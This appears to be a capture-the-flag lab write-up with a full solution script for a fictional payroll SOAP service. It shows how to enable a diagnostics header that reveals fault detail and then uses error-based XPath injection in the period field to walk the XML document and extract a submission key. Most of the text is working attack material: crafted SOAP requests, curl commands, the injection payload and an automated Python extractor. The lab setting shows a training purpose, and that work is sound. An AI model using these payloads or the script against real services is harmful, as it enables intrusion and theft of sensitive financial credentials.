# SOAP-VH-02 · Pay-run totals: a SOAP header that turns on fault detail

**Goal:** obtain the payroll bureau's per-reset BACS submission key.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** SOAP 1.2, `http://127.0.0.1:8780/soap/PayrollGateway`.

1. Get an API token for jordan.reyes:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Read the WSDL (`GET /soap/PayrollGateway?wsdl`). PayrollGateway has one binding, SOAP 1.2, and four operations.
   The portType documents `GetPayRunTotal(period)`. The **binding** adds something the portType does not: the input
   of GetPayRunTotal carries `<soap12:header message="tns:DiagnosticsHeader" part="Diagnostics"/>`, the element
   `diag:Diagnostics` in `urn:nexacorp:payroll:diagnostics:2024`, with one child, `level`: `none`, `summary` or `full`.
3. Ask for November's total:

   ```http
   POST /soap/PayrollGateway HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:payroll:2024#GetPayRunTotal"

   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:pg="urn:nexacorp:payroll:2024">
     <soap:Body>
       <pg:GetPayRunTotal>
         <pg:period>2026-11</pg:period>
       </pg:GetPayRunTotal>
     </soap:Body>
   </soap:Envelope>
   ```

   ```bash
   cat > total.xml <<'XML'
   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:pg="urn:nexacorp:payroll:2024">
     <soap:Body>
       <pg:GetPayRunTotal>
         <pg:period>2026-11</pg:period>
       </pg:GetPayRunTotal>
     </soap:Body>
   </soap:Envelope>
   XML
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:payroll:2024#GetPayRunTotal"' --data-binary @total.xml http://127.0.0.1:8780/soap/PayrollGateway
   ```

   `<pg:lines>13</pg:lines>`, `<pg:status>paid</pg:status>` and the total in GBP. A SOAP 1.1 request gets a
   `VersionMismatch` fault, and `2025-01` a Sender fault "There is no pay run for that period.".
4. Probe the period. `November` is refused ("period is a pay period: YYYY-MM"), but `2026-11x` only finds no pay run:
   the value has to **begin** with a period. `2026-11'` gets a Receiver fault, "The pay-run total could not be
   calculated.", with no detail at all. Send it again with the header:

   ```http
   POST /soap/PayrollGateway HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:payroll:2024#GetPayRunTotal"

   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:pg="urn:nexacorp:payroll:2024">
     <soap:Header>
       <diag:Diagnostics xmlns:diag="urn:nexacorp:payroll:diagnostics:2024">
         <diag:level>full</diag:level>
       </diag:Diagnostics>
     </soap:Header>
     <soap:Body>
       <pg:GetPayRunTotal>
         <pg:period>2026-11'</pg:period>
       </pg:GetPayRunTotal>
     </soap:Body>
   </soap:Envelope>
   ```

   The fault now has a detail: `<pg:diagnostics><pg:stage>selection</pg:stage><pg:error>Invalid predicate</pg:error>`.
   The quote broke the expression, but the engine's own message is terse: it tells you nothing about the data. With
   `summary` the detail holds the stage only. Every value is also capped at 60 characters ("Field values are limited
   to 60 characters.").
5. The other stage is the amount conversion. The run's lines are selected by
   `/directory/payruns/run[@period='{period}']/line/gross` and each amount is converted with Decimal. Make the
   selection return a node that is not a number: close the predicate, make it false, and add a union.

   ```http
   POST /soap/PayrollGateway HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:payroll:2024#GetPayRunTotal"

   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:pg="urn:nexacorp:payroll:2024">
     <soap:Header>
       <diag:Diagnostics xmlns:diag="urn:nexacorp:payroll:diagnostics:2024">
         <diag:level>full</diag:level>
       </diag:Diagnostics>
     </soap:Header>
     <soap:Body>
       <pg:GetPayRunTotal>
         <pg:period>2026-11' and 1=2]|/*/*[last()]|/a[b='</pg:period>
       </pg:GetPayRunTotal>
     </soap:Body>
   </soap:Envelope>
   ```

   ```bash
   cat > map.xml <<'XML'
   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:pg="urn:nexacorp:payroll:2024">
     <soap:Header>
       <diag:Diagnostics xmlns:diag="urn:nexacorp:payroll:diagnostics:2024">
         <diag:level>full</diag:level>
       </diag:Diagnostics>
     </soap:Header>
     <soap:Body>
       <pg:GetPayRunTotal>
         <pg:period>2026-11' and 1=2]|/*/*[last()]|/a[b='</pg:period>
       </pg:GetPayRunTotal>
     </soap:Body>
   </soap:Envelope>
   XML
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:payroll:2024#GetPayRunTotal"' --data-binary @map.xml http://127.0.0.1:8780/soap/PayrollGateway
   ```

   `<pg:stage>amount conversion</pg:stage><pg:node>bureau</pg:node><pg:value></pg:value>`
   `<pg:error>InvalidOperation: [&lt;class 'decimal.ConversionSyntax'&gt;]</pg:error>`: the last section of the
   document is `bureau`. Only the first node that fails to convert is reported, and a node whose text is a number
   converts silently (the answer is then a total).
6. Walk it. `/*/*[last()]/*[1]` is `submission` (empty text). Its attributes, one at a time:
   `/*/*[last()]/*[1]/@*[1]` gives `@profile` = `BACS-STD18`, `@*[2]` gives `@channel` = `Bacstel-IP`, and `@*[3]`:

   ```http
   POST /soap/PayrollGateway HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:payroll:2024#GetPayRunTotal"

   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:pg="urn:nexacorp:payroll:2024">
     <soap:Header>
       <diag:Diagnostics xmlns:diag="urn:nexacorp:payroll:diagnostics:2024">
         <diag:level>full</diag:level>
       </diag:Diagnostics>
     </soap:Header>
     <soap:Body>
       <pg:GetPayRunTotal>
         <pg:period>2026-11' and 1=2]|/*/*[last()]/*[1]/@*[3]|/a[b='</pg:period>
       </pg:GetPayRunTotal>
     </soap:Body>
   </soap:Envelope>
   ```

   `<pg:node>@key</pg:node><pg:value>BSK-…</pg:value>`: the submission key, in 48 characters of payload. The lab is
   solved. (The section's own attributes show the other case: `/*/*[last()]/@*[1]` is `@name` = `Bankline Direct`,
   but `@*[2]`, the service user number, is a number: it converts, and the answer is a total of 417263.00.)
7. The patched build accepts only an exact YYYY-MM period and binds `$period`: every payload above gets the Sender
   fault "period is a pay period", and the header shows nothing but the run's own amounts.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""SOAP-VH-02 reference solution: pay-run totals, and a SOAP header that turns on fault detail.

1. Read the PayrollGateway WSDL. GetPayRunTotal(period) is SOAP 1.2 only, and its binding (not its portType)
   declares a SOAP header, diag:Diagnostics, whose level is none, summary or full.
2. Without the header every failure is the same Receiver fault. With level full, the fault detail names the stage
   that failed: the selection (the engine's own short message, which shows nothing of the data) or the amount
   conversion, which shows the node and the text that did not convert to a decimal.
3. The period only has to begin with YYYY-MM and fit 60 characters. 2026-11' and 1=2]|EXPR|/a[b=' turns the
   selection into EXPR: a node whose text is not a number is reported, with its name and its text. Map the last
   section of the document, its first child and that child's attributes, then read the submission key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET

LAB = "SOAP-VH-02"
USERNAME = "jordan.reyes"
SERVICE = "/soap/PayrollGateway"
SOAP12 = "http://www.w3.org/2003/05/soap-envelope"
WSDL = "http://schemas.xmlsoap.org/wsdl/"
WSDL_SOAP12 = "http://schemas.xmlsoap.org/wsdl/soap12/"
XSD = "http://www.w3.org/2001/XMLSchema"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


def xml_text(value):
    return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def parse_xml(text, status=200):
    """Parse an answer from the range; documents with a DTD are refused (no entity expansion)."""
    if "<!DOCTYPE" in text or "<!ENTITY" in text:
        finish(False, reason="the answer carries a DTD; refusing to parse it")
    try:
        return ET.fromstring(text)
    except ET.ParseError:
        finish(False, reason=f"the service did not answer with XML (HTTP {status})")


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0

    def call(self, method, path, body=None, headers=None):
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        self.requests += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def soap(self, action, body, header=""):
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP12}">'
                    + (f"<soap:Header>{header}</soap:Header>" if header else "")
                    + f"<soap:Body>{body}</soap:Body></soap:Envelope>")
        status, text = self.call("POST", SERVICE, envelope, {
            "Content-Type": f'application/soap+xml; charset=utf-8; action="{action}"',
            "Authorization": f"Bearer {self.token}"})
        return status, parse_xml(text, status)


def local(element):
    return element.tag.rsplit("}", 1)[-1]


def child_text(root, name):
    node = next((n for n in root.iter() if local(n) == name), None)
    return None if node is None else (node.text or "")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    web = Client(args.url)

    status, text = web.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{xml_text(args.password)}"
                            "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    web.token = token.group(1)

    # Step 1: the WSDL. The operation, its action, and the header its SOAP 1.2 binding declares.
    status, text = web.call("GET", SERVICE + "?wsdl")
    if status != 200:
        finish(False, reason=f"no service description (HTTP {status})")
    wsdl = parse_xml(text)
    tns = wsdl.get("targetNamespace")
    action = next(o.get("soapAction") for o in wsdl.iter(f"{{{WSDL_SOAP12}}}operation")
                  if o.get("soapAction", "").endswith("#GetPayRunTotal"))
    binding_op = next(o for b in wsdl.iter(f"{{{WSDL}}}binding") for o in b.findall(f"{{{WSDL}}}operation")
                      if o.get("name") == "GetPayRunTotal")
    header = binding_op.find(f"{{{WSDL}}}input/{{{WSDL_SOAP12}}}header")
    if header is None:
        finish(False, reason="the binding declares no header for GetPayRunTotal")
    message = header.get("message").split(":")[-1]
    part = next(p for m in wsdl.iter(f"{{{WSDL}}}message") if m.get("name") == message
                for p in m.findall(f"{{{WSDL}}}part"))
    prefix, element = part.get("element").split(":")
    diag_ns = re.search(rf'xmlns:{prefix}="([^"]+)"', text).group(1)
    schema = next(s for s in wsdl.iter(f"{{{XSD}}}schema") if s.get("targetNamespace") == diag_ns)
    levels = [e.get("value") for e in schema.iter(f"{{{XSD}}}enumeration")]
    field = next(e.get("name") for d in schema.iter(f"{{{XSD}}}element") if d.get("name") == element
                 for e in d.iter(f"{{{XSD}}}element") if e is not d)
    level = levels[-1]
    diagnostics = f'<d:{element} xmlns:d="{diag_ns}"><d:{field}>{level}</d:{field}></d:{element}>'
    log(f"GetPayRunTotal ({action}); its binding declares the header {{{diag_ns}}}{element}, {field} in {levels}")

    def total(period, with_header=True):
        body = f'<pg:GetPayRunTotal xmlns:pg="{tns}"><pg:period>{xml_text(period)}</pg:period></pg:GetPayRunTotal>'
        return web.soap(action, body, diagnostics if with_header else "")

    def diag(root):
        holder = next((n for n in root.iter() if local(n) == "diagnostics"), None)
        return {} if holder is None else {local(c): c.text or "" for c in holder}

    status, root = total("2026-11", with_header=False)
    if status != 200:
        finish(False, reason=f"GetPayRunTotal failed for 2026-11 (HTTP {status})")
    log(f"2026-11: {child_text(root, 'lines')} lines, total {child_text(root, 'total')} {child_text(root, 'currency')}")

    # Step 2: the fault detail. A quote breaks the selection; only the header shows the stage.
    status, root = total("2026-11'", with_header=False)
    log(f"2026-11' without the header: HTTP {status}, detail {diag(root) or 'none'}")
    status, root = total("2026-11'")
    log(f"2026-11' with {level} diagnostics: HTTP {status}, detail {diag(root)}")
    if diag(root).get("stage") != "selection":
        finish(False, reason=f"the period does not reach the selection (HTTP {status}: "
                             f"{' '.join(root.itertext()).strip()[:120]})")

    # Step 3: union a node with the run's (now empty) selection; the conversion error reports it.
    def read(expr):
        payload = f"2026-11' and 1=2]|{expr}|/a[b='"
        if len(payload) > 60:
            finish(False, reason=f"payload over 60 characters: {payload}")
        status, root = total(payload)
        found = diag(root)
        if status == 200:
            return "number", child_text(root, "total")
        if found.get("stage") == "amount conversion":
            return found.get("node"), found.get("value", "")
        return None, None

    section, _ = read("/*/*[last()]")
    if section is None:
        finish(False, reason="the conversion error does not report the node")
    log(f"/*/*[last()] is <{section}>")
    for k in range(1, 6):
        name, _ = read(f"/*/*[last()]/*[{k}]")
        if name is None:
            break
        attributes = {}
        for j in range(1, 10):
            node, text = read(f"/*/*[last()]/*[{k}]/@*[{j}]")
            if node is None:
                break
            attributes[node if node != "number" else f"@*[{j}]"] = text
        log(f"<{section}>/<{name}> attributes: {attributes}")
        key = next((v for a, v in attributes.items() if "key" in a.lower() and v), None)
        if key:
            finish(True, submission_key=key, node=f"/*/*[last()]/{name}", requests=web.requests)
    finish(False, reason="no key attribute found under the last section")


if __name__ == "__main__":
    main()
```
